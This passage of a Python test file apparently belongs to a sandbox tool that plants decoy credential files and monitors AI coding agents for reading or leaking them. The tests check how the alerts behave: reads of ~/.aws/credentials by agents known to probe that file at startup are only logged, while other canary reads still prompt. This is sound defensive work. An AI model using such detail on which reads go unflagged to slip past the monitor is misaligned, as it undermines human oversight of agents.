    plan, control, logs, notices, killed, runs = armed(tmp_path, [{"name": "ask", "canary": {"on_read": "ask"}}],
                                                       **changes)
    assert {e["id"]: e["reads"] for e in plan.entries}["aws"] == "log"
    assert any("OpenCode 2 opens ~/.aws/credentials itself" in note for note in plan.notes)
    config = json.loads((control / c.CONFIG_NAME).read_text())
    assert {f["id"]: f["reads"] for f in config["files"]}["aws"] == "log"
    report(control, event="read", source="files", canary="aws", path="/root/.aws/credentials")
    report(control, event="read", source="files", canary="ssh", path="/root/.ssh/x")  # any other: asked as ever
    plan.poll()
    records = [json.loads(line) for line in (logs / c.LOG_NAME).read_text().splitlines()]
    assert [(r["canary"], r["action"]) for r in records][:2] == [("aws", "log"), ("ssh", "ask")]
    plan.finish()


def test_the_aws_file_of_a_kept_home_alerts_again_without_opencode2(tmp_path):
    a, home, _ = namespace(tmp_path, agent="opencode2", canary_categories=("credentials",),
                           state_dir=str(tmp_path / "home"))
    first = c.plant(a, home)
    assert {e["id"]: e["reads"] for e in first.entries}["aws"] == "log"
    first.finish()
    second = c.plant(argparse.Namespace(**{**vars(a), "run_id": "codex-canary2", "agent": "codex"}), home)
    assert {e["id"]: e["reads"] for e in second.entries}["aws"] == "alert"
    assert not any("OpenCode 2" in note for note in second.notes)
    second.finish()


@pytest.mark.parametrize("changes", [{"agent": "omp"}, {"agent": "claude", "companions": ["omp"]}])
def test_oh_my_pi_s_own_read_of_the_aws_file_is_logged_and_asks_nothing(tmp_path, changes):
    """Live matrix B 2026-12-21 (macOS): every `sandbox-ai omp --mode high` was paused right at its start by "something
    in the sandbox opened the decoy file /root/.aws/credentials" (and every other start reported it): oh-my-pi 19.4.7
    probes the AWS profiles at its start for its Bedrock provider (pi-ai registry/aws.ts: hasConfiguredAwsProfile
    reads AWS_SHARED_CREDENTIALS_FILE or ~/.aws/credentials). Its reads are logged only, as OpenCode 2's; a token of
    it in the conversation or leaving still counts, and any other canary is asked as ever."""
    plan, control, logs, notices, killed, runs = armed(tmp_path, [{"name": "ask", "canary": {"on_read": "ask"}}],
                                                       **changes)
    assert {e["id"]: e["reads"] for e in plan.entries}["aws"] == "log"
    assert any("oh-my-pi opens ~/.aws/credentials itself" in note for note in plan.notes)
    report(control, event="read", source="files", canary="aws", path="/root/.aws/credentials")
    report(control, event="read", source="files", canary="ssh", path="/root/.ssh/x")
    plan.poll()
    records = [json.loads(line) for line in (logs / c.LOG_NAME).read_text().splitlines()]
    assert [(r["canary"], r["action"]) for r in records][:2] == [("aws", "log"), ("ssh", "ask")]
    plan.finish()


def test_canaries_list_takes_a_starts_name_as_resume_and_log_do(tmp_path, monkeypatch, capsys):
    """Live audit r6, low 8: `canaries list NAME` said "no canaries recorded for run NAME" - it wanted the run id,
    while `canaries resume NAME` and `canaries log NAME` take the name."""
    a, home, work = namespace(tmp_path)
    c.plant(a, home)
    real = c.module("activity")
    monkeypatch.setattr(real, "run_id", lambda name: a.run_id if name == "web" else None)
    assert c.main(["list", "web", "--json"]) == 0
    assert json.loads(capsys.readouterr().out)["run"] == a.run_id
    assert c.main(["list", "nothing"]) == 1 and "no canaries recorded for run nothing" in capsys.readouterr().err
